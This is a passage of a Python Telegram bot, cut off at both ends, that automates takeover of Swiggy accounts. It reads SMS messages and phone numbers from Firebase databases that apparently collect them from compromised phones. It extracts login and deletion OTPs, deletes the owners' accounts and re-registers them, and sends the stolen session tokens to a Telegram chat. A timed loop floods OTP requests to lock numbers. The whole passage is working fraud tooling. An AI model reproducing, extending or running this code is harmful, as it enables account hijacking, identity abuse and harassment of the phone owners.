            _DB_STRUCT_CACHE[base] = resolved
            return resolved
    resolved = {"root": "clients", "msg": "messages/{id}"}
    _DB_STRUCT_CACHE[base] = resolved
    return resolved

async def fb_get_client_payload(fb_url: str, path: str) -> Any:
    status, data = await _http_raw("GET", f"{fb_url.rstrip('/')}/{path}", timeout=15, use_proxy=False)
    if status != 200: return None
    return data

async def fetch_clients(fb_url: str, online_only: Optional[bool] = None) -> List[Dict]:
    if online_only is None: online_only = ONLY_ONLINE
    struct = await detect_db_structure(fb_url)
    root_path = struct["root"]
    data = await fb_get_client_payload(fb_url, f"{root_path}.json")
    if not isinstance(data, dict):
        if root_path != "clients": data = await fb_get_client_payload(fb_url, "clients.json")
        if not isinstance(data, dict): return []
    out: List[Dict] = []
    for cid, info in data.items():
        if not isinstance(info, dict): continue
        is_on = _is_online(info)
        if online_only and not is_on: continue
        out.append({"id": cid, "name": info.get("modelName") or info.get("model") or info.get("deviceName") or cid, "phone": extract_phone_from_device(info), "online": is_on, "_root": root_path, "_msg_tpl": struct["msg"]})
    return out

async def fetch_phone_from_messages(fb_url: str, client_id: str) -> Optional[str]:
    base = fb_url.rstrip("/")
    struct = await detect_db_structure(base)
    dyn_sms = struct["msg"].replace("{id}", client_id)
    paths = list(dict.fromkeys([f"{base}/{dyn_sms}.json?orderBy=\"$key\"&limitToLast=15", f"{base}/messages/{client_id}.json?orderBy=\"$key\"&limitToLast=15", f"{base}/smsLogs/{client_id}.json?orderBy=\"$key\"&limitToLast=15", f"{base}/user_sms/{client_id}.json?orderBy=\"$key\"&limitToLast=15", f"{base}/All_User/Sms/{client_id}.json", f"{base}/All_Users/Sms/{client_id}.json"]))
    text_fields = ("body", "message", "text", "sms", "msg", "content")
    pats = [re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"), re.compile(r"\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b", re.IGNORECASE)]
    for url in paths:
        status, data = await _http_raw("GET", url, timeout=10, use_proxy=False)
        if status != 200 or not isinstance(data, dict): continue
        for mid in sorted(data.keys(), reverse=True):
            msg = data[mid]
            if not isinstance(msg, dict): continue
            text = ""
            for f in text_fields:
                v = msg.get(f)
                if v: text = str(v); break
            if not text or is_spam(text): continue
            for pat in pats:
                m = pat.search(text)
                if m:
                    num = re.sub(r"\D", "", m.group(1) or m.group(0))
                    if len(num) == 12 and num.startswith("91"): num = num[2:]
                    if len(num) == 10 and num[0] in "6789": return num
    return None

OTP_KEYWORDS = ["swiggy", "otp", "code", "verification", "login"]
OTP_PATTERNS = [re.compile(r"Use OTP (\d{6}) to log into your Swiggy account", re.IGNORECASE), re.compile(r"(\d{6})\s+is your Swiggy", re.IGNORECASE), re.compile(r"Swiggy.*?OTP.*?(\d{6})", re.IGNORECASE), re.compile(r"login code[:\s]*(\d{6})", re.IGNORECASE), re.compile(r"verification code[:\s]*(\d{6})", re.IGNORECASE), re.compile(r"(?<!\d)(\d{6})(?!\d)")]

async def fetch_otp_from_firebase(fb_url: str, client_id: str, trigger_ms: int, timeout: float = SMS_WAIT_TIMEOUT, exclude: Optional[set] = None) -> Optional[str]:
    exclude = exclude or set(); start = time.time(); floor = int(trigger_ms) - 5000
    base = fb_url.rstrip("/")
    struct = await detect_db_structure(base)
    dyn_sms = struct["msg"].replace("{id}", client_id)
    paths = list(dict.fromkeys([f"{base}/{dyn_sms}.json?orderBy=\"$key\"&limitToLast=30", f"{base}/messages/{client_id}.json?orderBy=\"$key\"&limitToLast=30", f"{base}/smsLogs/{client_id}.json?orderBy=\"$key\"&limitToLast=30", f"{base}/user_sms/{client_id}.json?orderBy=\"$key\"&limitToLast=30", f"{base}/All_User/Sms/{client_id}.json", f"{base}/All_Users/Sms/{client_id}.json", f"{base}/sms/{client_id}.json", f"{base}/Sms/{client_id}.json"]))
    text_fields = ("body", "message", "text", "sms", "msg", "content", "message_body", "Message", "Body", "Text", "SMS")
    while time.time() - start < timeout:
        for url in paths:
            status, data = await _http_raw("GET", url, timeout=8, use_proxy=False)
            if status != 200 or not isinstance(data, dict) or not data: continue
            for mid in sorted(data.keys(), reverse=True):
                msg = data[mid]
                if not isinstance(msg, dict): continue
                try:
                    mid_int = int(mid)
                    if 0 < mid_int < 10_000_000_000: mid_int *= 1000
                    if mid_int < floor: continue
                except (ValueError, TypeError):
                    msg_ts = 0
                    for tk in ("timestamp", "time", "date", "createdAt", "receivedAt", "ts"):
                        if tk in msg:
                            msg_ts = _extract_ts_ms(msg[tk])
                            if msg_ts > 0: break
                    if msg_ts > 0 and msg_ts < floor: continue
                text = ""
                for f in text_fields:
                    v = msg.get(f)
                    if v: text = str(v); break
                if not text or is_spam(text): continue
                sender = str(msg.get("sender") or msg.get("address") or msg.get("from") or msg.get("number") or msg.get("title") or "").lower()
                if not any(kw in f"{sender} {text.lower()}" for kw in OTP_KEYWORDS): continue
                for pat in OTP_PATTERNS:
                    m = pat.search(text)
                    if m:
                        otp = re.sub(r"\D", "", m.group(1) if m.groups() else m.group(0))
                        if len(otp) == 6 and otp not in exclude: return otp
        await asyncio.sleep(0.5)
    return None

# ─── SWIGGY AUTH ───
async def request_otp(phone: str) -> Dict:
    dev_id = secrets.token_hex(8); headers = _build_dynamic_headers(dev_id)
    status, data = await _http_json("GET", f"{PROFILE_BASE_URL}/api/v3/app/sms_otp", headers=headers, params={"mobile": phone}, timeout=15)
    if status == 200 and data.get("statusCode") == 0:
        tid = data.get("tid"); sid = data.get("sid")
        if not sid and tid: sid = _decode_token_payload(tid).get("sid")
        return {"ok": True, "tid": tid, "sid": sid, "deviceId": str(data.get("deviceId") or dev_id), "phone": phone, "headers": headers}
    return {"ok": False, "msg": data.get("statusMessage") or data.get("error") or f"HTTP {status}"}

async def complete_signup_if_needed(session: Dict, pending: Dict, phone: str, name: Optional[str] = None) -> None:
    nm = name or SIGNUP_NAME; email = _random_email(nm)
    dev_id = str(session.get("deviceId") or pending.get("deviceId") or secrets.token_hex(8))
    headers = dict(pending.get("headers") or _build_dynamic_headers(dev_id)); headers["swuid"] = dev_id; headers["deviceid"] = dev_id
    if session.get("tid"): headers["tid"] = str(session["tid"])
    if session.get("sid"): headers["sid"] = str(session["sid"])
    if session.get("token"): headers["token"] = str(session["token"])
    for url, payload in [(f"{PROFILE_BASE_URL}/api/v2/user/finish_signup", {"name": nm, "email": email, "mobile": phone, "referral_code": "", "cloningSignalsData": CLONING_SIGNALS_DATA}), (f"{PROFILE_BASE_URL}/api/v3/app/register", {"name": nm, "email": email, "mobile": phone, "referral_code": "", "cloningSignalsData": CLONING_SIGNALS_DATA})]:
        status, data = await _http_json("POST", url, headers=headers, json_body=payload, timeout=15)
        if not isinstance(data, dict): continue
        inner = data.get("data") if isinstance(data.get("data"), dict) else {}
        for key in ("token", "tid", "sid"):
            if inner.get(key): session[key] = inner[key]
            elif data.get(key): session[key] = data[key]
        if data.get("_hdr_tid") and not inner.get("tid"): session["tid"] = data["_hdr_tid"]
        if data.get("_hdr_token") and not inner.get("token"): session["token"] = data["_hdr_token"]
        if data.get("_hdr_sid") and not inner.get("sid"): session["sid"] = data["_hdr_sid"]
        uid = (_fetch_user_id_from_jwt(str(session.get("tid") or "")) or _fetch_user_id_from_jwt(str(session.get("token") or "")) or inner.get("customer_id") or inner.get("customerId") or inner.get("user_id") or data.get("customer_id"))
        if uid and str(uid).strip() not in ("", "0", "None", "null"):
            uid_s = str(uid).strip(); session["userid"] = uid_s; session["customerId"] = uid_s
            if not session.get("sid") and session.get("tid"): session["sid"] = _decode_token_payload(session["tid"]).get("sid") or session.get("sid")
            return

async def verify_otp(pending: Dict, otp: str, *, name: Optional[str] = None) -> Dict:
    phone_num = str(pending.get("phone") or ""); dev_id = str(pending.get("deviceId") or secrets.token_hex(8))
    headers = dict(pending.get("headers") or _build_dynamic_headers(dev_id))
    if pending.get("tid"): headers["tid"] = pending["tid"]
    if pending.get("sid"): headers["sid"] = str(pending["sid"])
    headers["swuid"] = dev_id; headers["deviceid"] = dev_id
    status, data = await _http_json("POST", f"{PROFILE_BASE_URL}/api/v3/app/login/verify", headers=headers, params={"otp_source": "Sms-manual"}, json_body={"cloningSignalsData": CLONING_SIGNALS_DATA, "otp": str(otp)}, timeout=15)
    if not isinstance(data, dict): data = {}
    if status != 200 or data.get("statusCode") != 0:
        return {"ok": False, "msg": data.get("statusMessage", f"Verification failed (HTTP {status})"), "raw": data}
    session: Dict[str, Any] = {}; inner = data.get("data") if isinstance(data.get("data"), dict) else {}
    for key in ("token", "tid", "sid"):
        if inner.get(key): session[key] = inner[key]
        elif data.get(key): session[key] = data[key]
    if not session.get("tid") and data.get("_hdr_tid"): session["tid"] = data["_hdr_tid"]
    if not session.get("token") and data.get("_hdr_token"): session["token"] = data["_hdr_token"]
    if not session.get("sid"): session["sid"] = data.get("_hdr_sid") or _decode_token_payload(str(session.get("tid") or "")).get("sid") or pending.get("sid") or ""
    session["deviceId"] = str(data.get("deviceId") or inner.get("deviceId") or dev_id); session["mobile"] = phone_num; session["phone"] = phone_num
    uid = (_fetch_user_id_from_jwt(str(session.get("tid") or "")) or _fetch_user_id_from_jwt(str(session.get("token") or "")) or inner.get("customer_id") or inner.get("customerId") or inner.get("user_id"))
    if uid and str(uid).strip() not in ("", "0", "None", "null"):
        uid_s = str(uid).strip(); session["userid"] = uid_s; session["customerId"] = uid_s
    else:
        await complete_signup_if_needed(session, pending, phone_num, name=name)
        uid2 = (session.get("userid") or _fetch_user_id_from_jwt(str(session.get("tid") or "")) or _fetch_user_id_from_jwt(str(session.get("token") or "")))
        if uid2 and str(uid2).strip() not in ("", "0", "None", "null"):
            uid_s = str(uid2).strip(); session["userid"] = uid_s; session["customerId"] = uid_s
    if not session.get("token") and session.get("tid"): session["token"] = session["tid"]
    return {"ok": True, "session": session, "raw": data}

def _auth_headers(session: Dict) -> Dict[str, str]:
    device = str(session.get("deviceId") or _random_device_id())
    access = str(session.get("token") or ""); tid = str(session.get("tid") or ""); sid = str(session.get("sid") or "")
    h = _build_dynamic_headers(device)
    if access: h["x-swiggy-auth"] = access; h["token"] = access
    elif tid: h["token"] = tid
    if tid: h["Tid"] = tid; h["tid"] = tid
    if sid: h["sid"] = sid
    cid = str(session.get("customerId") or session.get("userid") or "")
    if cid and cid != "0": h["customerId"] = cid; h["userId"] = cid
    return h

DELETE_STATUS = {0: "ok", 9: "otp_limit_exceeded", 23: "user_eligible_for_archive", 24: "user_not_found", 25: "cancellation_charges_present", 26: "active_order_present", 28: "archive_otp_initiated", 29: "invalid_otp", 30: "archive_failed", 31: "logout_failed", 32: "validating_exception", 33: "archive_success", 34: "swiggy_pay_balance_present", 999: "session_invalid"}
def _sc(data: Dict) -> int:
    try: return int(data.get("statusCode")) if data.get("statusCode") is not None else -1
    except Exception: return -1

def _merge_session_tokens(session: Dict, data: Dict) -> None:
    if not isinstance(data, dict): return
    inner = data.get("data") if isinstance(data.get("data"), dict) else {}
    for src in (data, inner):
        for k in ("token", "tid", "sid"):
            if src.get(k): session[k] = src[k]
        for k in ("deviceId", "device_id"):
            if src.get(k): session["deviceId"] = str(src[k])
    uid = _fetch_user_id_from_jwt(str(session.get("tid") or ""))
    if uid: session["userid"] = uid; session["customerId"] = uid

async def request_delete_otp(session: Dict) -> Dict:
    if not session.get("token") and not session.get("tid"): return {"ok": False, "msg": "No session token — login first"}
    status, data = await _http_json("GET", f"{PROFILE_BASE_URL}/api/v1/delete/user_check", headers=_auth_headers(session), timeout=22)
    if not isinstance(data, dict): data = {}
    sc = _sc(data); msg = data.get("statusMessage") or data.get("statusTitle") or f"HTTP {status}"
    _merge_session_tokens(session, data)
    if status == 200 and sc == 28: return {"ok": True, "statusCode": 28, "msg": msg, "data": data}
    if sc == 999: return {"ok": False, "statusCode": 999, "msg": "session_invalid", "data": data}
    if sc in (25, 26, 34): return {"ok": False, "blocked": True, "statusCode": sc, "msg": f"{DELETE_STATUS.get(sc, msg)} — {msg}", "data": data}
    if sc == 24: return {"ok": False, "statusCode": 24, "msg": "user_not_found (not registered)", "data": data}
    if sc == 9: return {"ok": False, "blocked": True, "statusCode": 9, "msg": f"otp_limit_exceeded — {msg}", "data": data}
    return {"ok": False, "statusCode": sc, "msg": f"user_check_fail: sc={sc} {msg}", "data": data}

async def confirm_delete(session: Dict, otp: str) -> Dict:
    otp = re.sub(r"\D", "", str(otp or ""))
    if not (4 <= len(otp) <= 8): return {"ok": False, "msg": "Invalid OTP format"}
    status, data = await _http_json("POST", f"{PROFILE_BASE_URL}/api/v1/delete/user", headers=_auth_headers(session), json_body={"otp": otp}, timeout=22)
    if not isinstance(data, dict): data = {}
    sc = _sc(data); msg = data.get("statusMessage") or data.get("statusTitle") or f"HTTP {status}"
    _merge_session_tokens(session, data)
    if status == 200 and sc == 33: return {"ok": True, "statusCode": 33, "msg": "archive_success", "data": data}
    if sc == 29: return {"ok": False, "statusCode": 29, "msg": "invalid_otp", "data": data}
    if sc == 999: return {"ok": False, "statusCode": 999, "msg": "session_invalid", "data": data}
    if sc in (25, 26, 34): return {"ok": False, "blocked": True, "statusCode": sc, "msg": f"blocked: {DELETE_STATUS.get(sc, msg)}", "data": data}
    return {"ok": False, "statusCode": sc, "msg": f"delete_fail: sc={sc} {msg}", "data": data}

async def signup_account(phone: str, name: str, session: Dict) -> Dict:
    h = _auth_headers(session); h["x-network-quality"] = "MODERATE"
    status, data = await _http_json("POST", f"{PROFILE_BASE_URL}/api/v3/app/signup", headers=h, json_body={"cloningSignalsData": CLONING_SIGNALS_DATA, "signUp": {"mobile": phone, "name": name}}, timeout=20)
    if status != 200: return {"ok": False, "msg": f"HTTP {status}"}
    sc = _sc(data) if isinstance(data, dict) else -1
    msg = str((data or {}).get("statusMessage", "")).lower()
    if sc == 0:
        inner = data.get("data") or {}
        if isinstance(inner, dict):
            for k in ("token", "tid", "sid"):
                if inner.get(k): session[k] = inner[k]
        _merge_session_tokens(session, data); return {"ok": True, "raw": data}
    if sc == 3 or "already exist" in msg: return {"ok": False, "msg": "ALREADY_EXIST", "raw": data}
    return {"ok": False, "msg": str(data)[:120], "raw": data}

def _ensure_token(session: Dict) -> Dict:
    if not str(session.get("token") or "").strip() and session.get("tid"): session["token"] = session["tid"]
    if not str(session.get("tid") or "").strip() and session.get("token"): session["tid"] = session["token"]
    if not str(session.get("sid") or "").strip() and session.get("tid"):
        sid_jwt = _decode_token_payload(str(session.get("tid") or "")).get("sid")
        if sid_jwt: session["sid"] = str(sid_jwt)
    uid = (session.get("userid") or session.get("customerId") or _fetch_user_id_from_jwt(str(session.get("tid") or "")) or _fetch_user_id_from_jwt(str(session.get("token") or "")))
    if uid and str(uid).strip() not in ("", "0", "None", "null"):
        session["userid"] = str(uid).strip(); session["customerId"] = str(uid).strip()
    return session

# ─── AUTO-LOCK & LIMIT-HIT RETRY LOOP ───
async def trigger_otp_lock_once(phone: str, max_hits: int = 3) -> Dict[str, Any]:
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    sent = 0; last_msg = ""
    for i in range(max_hits):
        try: res = await request_otp(phone)
        except Exception as exc: last_msg = str(exc)[:80]; break
        if res.get("ok"):
            sent += 1; await asyncio.sleep(1.5)
        else:
            last_msg = str(res.get("msg") or "error"); break
    return {"phone": phone, "sent": sent, "last_msg": last_msg}

async def run_auto_lock_cycle(bot, chat_id: int, phones: List[str], hits_per_phone: int = 10, label: str = "3h Auto-Lock"):
    if not phones: return
    await _send_long_bot(bot, chat_id, f"🔒 *{label}* started for *{len(phones)}* number(s)...")
    report = [f"🔒 *{label} Report*"]
    for ph in phones:
        r = await trigger_otp_lock_once(ph, max_hits=hits_per_phone)
        status = f"sent {r['sent']}x"
        if r["last_msg"]: status += f" (stopped: `{r['last_msg'][:40]}`)"
        report.append(f"• `{ph}` — {status}")
    await _send_long_bot(bot, chat_id, "\n".join(report))

async def retry_limit_hit_numbers(bot, chat_id: int):
    """Every 3h, retry Swiggy limit-hit numbers. If limit clears, run Delete -> Signup -> JSON and lock."""
    if not limit_hits: return
    snapshot = list(limit_hits.items())
    await _send_long_bot(bot, chat_id, f"⏳ *Retrying {len(snapshot)} Limit-Hit number(s)...*")
    for phone, info in snapshot:
        fb_url = info.get("fb_url", ""); cid = info.get("client_id", "")
        if not fb_url or not cid: continue
        res = await check_and_delete_one(fb_url, cid, phone, 0)
        if res.get("status") == "success":
            sr = await signup_one(fb_url, cid, phone, 0, res.get("deleted", False))
            if sr.get("status") in ("success", "partial"):
                sess = sr.get("session") or {}
                if sess:
                    canon = canonical_session(sess)
                    if not canon["mobile"]: canon["mobile"] = phone
                    active_sessions[canon["mobile"]] = canon
                    try: await _push_json(bot, chat_id, canon["mobile"], session_json_text(canon))
                    except Exception: pass
                    clear_limit_hit(phone)
                    if canon["mobile"] not in locked_phones:
                        locked_phones.append(canon["mobile"]); save_locked_phones()
                    await run_auto_lock_cycle(bot, chat_id, [canon["mobile"]], hits_per_phone=3, label="Recovered JSON 3x Lock")
        else:
            reason = str(res.get("reason") or "")
            if is_limit_error(reason):
                record_limit_hit(phone, fb_url, cid, reason)

async def auto_lock_loop_runner(app: Application, chat_id: int):
    global automation_enabled
    try:
        while True:
            await asyncio.sleep(LOCK_INTERVAL_SEC)
            if not automation_enabled: continue
            if locked_phones:
                await run_auto_lock_cycle(app.bot, chat_id, list(dict.fromkeys(locked_phones)), hits_per_phone=10, label="3h Auto-Lock Cycle")
            if limit_hits:
                await retry_limit_hit_numbers(app.bot, chat_id)
    except asyncio.CancelledError:
        log.info("auto-lock loop cancelled"); raise

def ensure_auto_lock_loop(app: Application, chat_id: int):
    global lock_loop_task
    if automation_enabled and (lock_loop_task is None or lock_loop_task.done()):
        lock_loop_task = asyncio.create_task(auto_lock_loop_runner(app, chat_id))

def _parse_schedule_time(day_choice: str, raw_time: str) -> Optional[datetime]:
    raw_time = raw_time.strip().upper(); now = datetime.now(); parsed_t = None
    for fmt in ("%H:%M", "%I:%M %p", "%I:%M%p", "%I %p", "%I%p"):
        try: parsed_t = datetime.strptime(raw_time, fmt).time(); break
        except ValueError: continue
    if parsed_t is None: return None
    target_date = now.date() if day_choice == "today" else (now.date() + timedelta(days=1))
    return datetime.combine(target_date, parsed_t)

async def scheduled_job_runner(app: Application, chat_id: int, target_dt: datetime):
    global batch_running, batch_stop_requested, schedule_target_dt
    try:
        run_at = target_dt - timedelta(hours=3)
        wait_sec = (run_at - datetime.now()).total_seconds()
        if wait_sec > 0:
            await _send_long_bot(app.bot, chat_id, f"⏰ *Schedule set!*\nTarget time: `{target_dt.strftime('%Y-%m-%d %H:%M')}`\nBatch start (3h before): `{run_at.strftime('%Y-%m-%d %H:%M')}`\nWaiting *{int(wait_sec // 60)} min*...")
            await asyncio.sleep(wait_sec)
        else:
            await _send_long_bot(app.bot, chat_id, f"⏰ 3h window already started for `{target_dt.strftime('%Y-%m-%d %H:%M')}` — starting batch now!")
        attempt = 0
        while automation_enabled:
            attempt += 1
            if batch_running: await asyncio.sleep(5); continue
            batch_running = True; batch_stop_requested = False
            before_count = len(ready_json_files())
            await _send_long_bot(app.bot, chat_id, f"⏰ *Scheduled Batch Attempt #{attempt}* starting (Delete → Re-Login → JSON)...")
            await run_batch(app, chat_id)
            if len(ready_json_files()) > before_count or locked_phones: break
            await _send_long_bot(app.bot, chat_id, "⚠️ No JSON created yet — retrying in 30 seconds until JSON is made...")
            await asyncio.sleep(30)
        schedule_target_dt = None
        ensure_auto_lock_loop(app, chat_id)
        await _send_long_bot(app.bot, chat_id, "✅ *Scheduled JSON done!* 3-hour auto-lock loop is active.")
    except asyncio.CancelledError:
        schedule_target_dt = None; log.info("scheduled job cancelled"); raise

# ─── FIREBASE & USERS ───
def load_firebase_urls() -> List[str]:
    if not os.path.isfile(FIREBASE_CONF_FILE): return []
    try:
        with open(FIREBASE_CONF_FILE) as f: data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out = []
        for u in urls:
            if not u: continue
            try: out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"): s += ".com"
                out.append(s)
        seen, clean = set(), []
        for u in out:
            if u not in seen: seen.add(u); clean.append(u)
        return clean
    except Exception: return []

def save_firebase_urls(urls: List[str]) -> None:
    with open(FIREBASE_CONF_FILE, "w") as f:
        json.dump({"urls": [u.strip().rstrip("/") for u in urls]}, f, indent=2)

def add_firebase_url(url: str) -> List[str]:
    urls = load_firebase_urls()
    try: url = _normalize_fb_url(url)
    except Exception:
        url = url.strip().rstrip("/")
        if url.endswith(".firebaseio"): url += ".com"
    if url and url not in urls:
        urls.append(url); save_firebase_urls(urls)
    return urls

def clear_firebase_urls() -> None: save_firebase_urls([])

def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE): bot_users = {}; return
    try:
        with open(USERS_FILE) as f: raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception: bot_users = {}

def save_bot_users() -> None:
    try:
        with open(USERS_FILE, "w") as f: json.dump({str(k): v for k, v in bot_users.items()}, f, indent=2)
    except Exception as e: log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool: return uid in ADMIN_IDS
def is_approved(uid: int) -> bool: return is_admin(uid)

def register_user(user) -> Dict:
    uid = int(user.id); rec = bot_users.get(uid) or {}
    rec.update({"name": (user.full_name or user.first_name or "Admin")[:80], "username": (user.username or "")[:64], "joined_at": rec.get("joined_at") or time.time(), "approved": True, "banned": False})
    bot_users[uid] = rec; save_bot_users(); return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w") as f: f.write(str(chat_id))

async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None):
    kwargs = dict(parse_mode=parse_mode)
    if reply_markup is not None: kwargs["reply_markup"] = reply_markup
    if len(text) <= MAX_MSG:
        try: await bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except Exception as e: log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try: await bot.send_message(chat_id=chat_id, text=buf, **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
            except Exception as e: log.warning(f"send: {e}")
            first = False; buf = line
        else: buf = f"{buf}\n{line}" if buf else line
    if buf:
        try: await bot.send_message(chat_id=chat_id, text=buf, **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
        except Exception as e: log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None):
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup); return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown"); buf = line
        else: buf = (buf + "\n" + line) if buf else line
    if buf: await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot; self.chat_id = chat_id; self.message_id: Optional[int] = None; self.last = 0.0; self.lock = asyncio.Lock()
    async def start(self, text: str):
        try: m = await self.bot.send_message(chat_id=self.chat_id, text=text); self.message_id = m.message_id
        except Exception as e: log.warning(f"progress start: {e}")
    async def update(self, text: str, force: bool = False):
        if not self.message_id: return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
            try: await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text); self.last = time.monotonic()
            except Exception: pass
    async def finish(self, text: str):
        if not self.message_id: await _send_long_bot(self.bot, self.chat_id, text); return
        try:
            if len(text) <= MAX_MSG: await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else: await _send_long_bot(self.bot, self.chat_id, text)
        except Exception: await _send_long_bot(self.bot, self.chat_id, text)

# ─── CHECK → DELETE → SIGNUP ───
async def check_and_delete_one(fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    if phone in STALE_NUMBERS: result["reason"] = "stale_blacklist"; return result
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = str(sdata.get("msg", "?"))
        result["reason"] = f"send_fail: {err}"
        if is_limit_error(err): record_limit_hit(phone, fb_url, client_id, result["reason"])
        return result
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp: result["reason"] = "no_otp"; return result
    v = await verify_otp(sdata, otp)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        err = v.get("msg", "verify_fail")
        if err in ("no_token", "stale_session"): result["reason"] = "stale_or_deleted"; mark_stale(phone)
        else: result["reason"] = f"verify_fail: {err}"
        return result
    session = v["session"]; session["_fb"] = fb_url; result["session"] = session
    d = await request_delete_otp(session)
    if not d.get("ok"):
        sc = d.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; mark_stale(phone)
        elif sc == 24: result["reason"] = "not_registered"; result["status"] = "success"
        else: result["reason"] = f"user_check_fail: sc={sc}"
        return result
    trigger_ms = int(time.time() * 1000)
    del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
    if not del_otp: result["reason"] = "no_delete_otp"; return result
    d2 = await confirm_delete(session, del_otp)
    if not d2.get("ok"):
        sc = d2.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; mark_stale(phone)
        else: result["reason"] = f"delete_fail: sc={sc}"
        return result
    result["deleted"] = True; result["status"] = "success"; return result

async def signup_one(fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = str(sdata.get("msg", "?"))
        result["reason"] = f"send_fail: {err}"
        if is_limit_error(err): record_limit_hit(phone, fb_url, client_id, result["reason"])
        return result
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp: result["reason"] = "no_otp"; return result
    v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        result["reason"] = f"verify_fail: {v.get('msg')}"; return result
    session = v["session"]; session["_fb"] = fb_url
    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
        d = await request_delete_otp(session)
        if d.get("ok"):
            trigger_ms = int(time.time() * 1000)
            del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
            if del_otp:
                d2 = await confirm_delete(session, del_otp)
                if d2.get("ok"): s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok"):
        result["reason"] = str(s.get("msg"))[:120]
        if session.get("token"): _ensure_token(session); result["status"] = "partial"; result["session"] = session
        return result
    _ensure_token(session); result["status"] = "success"; result["session"] = session; return result

async def _push_json(bot, chat_id: int, phone: str, txt: str) -> str:
    path = store_session_txt(phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8")); bio.name = f"{phone}.txt"
    try: await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e: log.warning(f"send json {phone}: {e}")
    return path

async def process_panel(fb_url: str, panel_idx: int, total_panels: int, bot, chat_id: int) -> Dict[str, int]:
    counts = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    clients = await fetch_clients(fb_url)
    if not clients: return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone == "-": phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean: devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs: return counts
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    async def _check(dev):
        async with sem:
            try: return await check_and_delete_one(dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc: return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}
    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    for r in check_results:
        counts["checked"] += 1
        if r.get("reason") == "stale_blacklist": counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"): counts["deleted"] += 1
            survivors.append(r)
        else: counts["failed"] += 1
    await _send_long_bot(bot, chat_id, f"📊 Panel {panel_idx}/{total_panels} check done\n   checked: {counts['checked']} | deleted: {counts['deleted']} | fail: {counts['failed']}")
    if not survivors: return counts
    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc: return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}
    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    newly_created: List[str] = []
    for sr in signup_results:
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1; sess = sr.get("session") or {}
            if sess:
